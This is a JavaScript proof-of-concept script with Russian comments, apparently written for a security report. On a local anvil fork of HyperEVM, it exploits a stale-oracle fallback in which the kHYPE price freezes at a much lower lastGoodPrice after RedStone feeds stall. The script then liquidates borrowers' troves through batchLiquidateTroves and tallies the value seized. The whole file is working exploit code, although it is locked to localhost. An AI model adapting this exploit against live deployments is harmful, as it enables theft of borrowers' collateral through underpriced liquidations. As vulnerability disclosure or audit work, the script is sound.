// a0/poc_khype_fork.mjs — PoC НА ЛОКАЛЬНОМ FORK (anvil, http://127.0.0.1:8547). Никаких mainnet-вызовов: адрес жёстко проверяется.
// Сценарий: RedStone перестаёт обновлять фиды >24ч → фид kHYPE переключается на замороженный lastGoodPrice ($24.64 вместо $62.14)
// → batchLiquidateTroves ликвидирует трпы по заниженной цене.
const URL0 = 'http://127.0.0.1:8547';
if (!/^http:\/\/127\.0\.0\.1:\d+$/.test(URL0)) throw new Error('only local fork');
let id = 1;
const R = async (method, params = []) => {
  const r = await fetch(URL0, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: id++, method, params }) });
  const j = await r.json();
  if (j.error) throw new Error(`${method}: ${JSON.stringify(j.error).slice(0, 220)}`);
  return j.result;
};
const parse = (s) => Object.fromEntries((s ?? '').split(';').filter(Boolean).map((kv) => { const i = kv.indexOf('='); return [kv.slice(0, i), kv.slice(i + 1)]; }));
const SIG = parse(process.env.SIGS), TOPIC = parse(process.env.TOPICS);
const PF = '0x0a04e685f12e47b22b03c3763add63f1dd73265c', TM = '0x7c07bb77b1cf9a5b40d92f805c10d90c90957e4a', ST = '0x6bc81472c10ec526c14c8b0e8faa282f9368f86f', BO = '0x3a2a181ab6e4ffb77c87ee201041a0806dadc397';
const ACC = '0xf39fd6e51aad88f6f4ce6ab8827279cfffb92266'; // anvil account #0 (локальный, публичный тест-ключ)
const words = (hex) => { const b = hex.replace(/^0x/, ''); const out = []; for (let i = 0; i < b.length; i += 64) out.push(BigInt('0x' + b.slice(i, i + 64))); return out; };
const pad = (v) => BigInt(v).toString(16).padStart(64, '0');
const call = async (to, data) => { try { return { ok: true, w: words(await R('eth_call', [{ to, data }, 'latest'])) }; } catch (e) { return { ok: false, error: String(e.message).slice(0, 200) }; } };
const usd = (w) => Number(w / 10n ** 12n) / 1e6;
const ts = () => new Date().toISOString().slice(11, 19);

const ver = await R('web3_clientVersion'), chain = BigInt(await R('eth_chainId'));
console.log(`[${ts()}] client="${ver}" chainId=${chain}`);
if (!/anvil/i.test(ver) || chain !== 999n) throw new Error('это не локальный anvil-форк HyperEVM — стоп');
const blk0 = await R('eth_getBlockByNumber', ['latest', false]);
console.log(`[${ts()}] fork block ${BigInt(blk0.number)} ts ${new Date(Number(blk0.timestamp) * 1000).toISOString()}`);

// 0) trove ids
let cur = (await call(ST, SIG.getFirst)).w[0];
const ids = [];
while (cur !== 0n && ids.length < 80) { ids.push(cur); cur = (await call(ST, SIG.getNext + pad(cur))).w[0]; }
console.log(`troves: ${ids.length}`);
const mcr = await call(BO, SIG.MCR);
console.log(`MCR = ${mcr.ok ? Number(mcr.w[0]) / 1e16 + '%' : mcr.error}`);

// 1) базовое состояние
const fp0 = await call(PF, SIG.fetchPrice);
const price0 = fp0.w[0];
console.log(`[${ts()}] ДО: fetchPrice=$${usd(price0)} (fail=${fp0.w[1]}); lastGoodPrice=$${usd((await call(PF, SIG.lastGoodPrice)).w[0])}; priceSource=${(await call(PF, SIG.priceSource)).w[0]}`);
const before = [];
for (const t of ids) {
  const tv = await call(TM, SIG.Troves + pad(t));
  const iLive = (await call(TM, SIG.gcur + pad(t) + pad(price0))).w[0];
  const iLast = (await call(TM, SIG.gcur + pad(t) + pad((await call(PF, SIG.lastGoodPrice)).w[0]))).w[0];
  before.push({ id: t.toString(), words: tv.ok ? tv.w.map(String) : tv.error, icrLive: Number(iLive) / 1e16, icrLast: Number(iLast) / 1e16 });
}
console.log('первые 3 troves (raw words Troves(id)): ' + JSON.stringify(before.slice(0, 3)));
const encIds = () => pad(0x20) + pad(ids.length) + ids.map(pad).join('');
const base = await call(TM, SIG.batchLiquidateTroves + encIds().slice(64));
console.log(`[${ts()}] ДО: eth_call batchLiquidateTroves(все ${ids.length}) → ${base.ok ? 'УСПЕХ (неожиданно!)' : 'revert: ' + base.error}`);

// 2) «RedStone молчит 25 часов»: сдвигаем время форка
const T = Number(blk0.timestamp) + 25 * 3600;
let mined = null;
for (const p of [[T], [{ timestamp: T }]]) { try { mined = await R('evm_mine', p); break; } catch (e) { console.log('evm_mine', JSON.stringify(p), 'ERR', String(e.message).slice(0, 120)); } }
const blk1 = await R('eth_getBlockByNumber', ['latest', false]);
console.log(`[${ts()}] время форка: ${new Date(Number(blk0.timestamp) * 1000).toISOString()} → ${new Date(Number(blk1.timestamp) * 1000).toISOString()} (+${((Number(blk1.timestamp) - Number(blk0.timestamp)) / 3600).toFixed(2)} ч)`);

// 3) после сдвига: цена фида
const fp1 = await call(PF, SIG.fetchPrice);
console.log(`[${ts()}] ПОСЛЕ: eth_call fetchPrice → ${fp1.ok ? `$${usd(fp1.w[0])} (oracleFailure=${fp1.w[1]})` : 'ERR ' + fp1.error}`);
const sim = await call(TM, SIG.batchLiquidateTroves + encIds().slice(64));
console.log(`[${ts()}] ПОСЛЕ: eth_call batchLiquidateTroves(все ${ids.length}) → ${sim.ok ? 'УСПЕХ (ликвидация проходит)' : 'revert: ' + sim.error}`);

// 4) реальная транзакция на ЛОКАЛЬНОМ форке → событие Liquidation
const txh = await R('eth_sendTransaction', [{ from: ACC, to: TM, data: SIG.batchLiquidateTroves + encIds().slice(64), gas: '0x' + (18_000_000).toString(16) }]);
const rc = await R('eth_getTransactionReceipt', [txh]);
if (!rc) throw new Error('нет_receipt');
console.log(`[${ts()}] tx ${txh} status=${rc.status} gasUsed=${BigInt(rc.gasUsed)} logs=${rc.logs.length}`);
const liq = rc.logs.filter((l) => l.topics[0]?.toLowerCase() === TOPIC.Liquidation.toLowerCase());
for (const l of liq) {
  const d = words(l.data);
  console.log(`Liquidation: debtOffsetBySP=${Number(d[0]) / 1e18} debtRedistributed=${Number(d[1]) / 1e18} feUSDGasComp=${Number(d[2]) / 1e18} collGasComp=${Number(d[3]) / 1e18} collSentToSP=${Number(d[4]) / 1e18} collRedistributed=${Number(d[5]) / 1e18} collSurplus=${Number(d[6]) / 1e18} price=$${usd(d[9])}`);
  const seized = d[3] + d[4] + d[5], debt = d[0] + d[1];
  console.log(`  ИТОГО изъято kHYPE: ${Number(seized) / 1e18} (реальная стоимость при живой цене $${usd(price0)}: $${(Number(seized) / 1e18 * usd(price0)).toLocaleString('en-US', { maximumFractionDigits: 0 })}); погашено долга feUSD: ${Number(debt) / 1e18}; излишек возвращён заёмщикам: ${Number(d[6]) / 1e18} kHYPE`);
  console.log(`  чистый перевод от заёмщиков к SP/др. трпов/ликвидатору ≈ $${(Number(seized) / 1e18 * usd(price0) - Number(debt) / 1e18).toLocaleString('en-US', { maximumFractionDigits: 0 })}`);
}
const ops = rc.logs.filter((l) => l.topics[0]?.toLowerCase() === TOPIC.TroveOperation.toLowerCase());
console.log(`событий TroveOperation: ${ops.length}`);
const size1 = await call(ST, SIG.getSize);
console.log(`sortedTroves.getSize после: ${size1.w[0]}; priceSource=${(await call(PF, SIG.priceSource)).w[0]} (0=primary,1=HYPEUSDxCanonical,2=lastGoodPrice); lastGoodPrice=$${usd((await call(PF, SIG.lastGoodPrice)).w[0])}; BO.isTemporaryShutdown=${(await call(BO, SIG.isTemporaryShutdown)).w[0]}`);
console.log('DONE ' + new Date().toISOString());
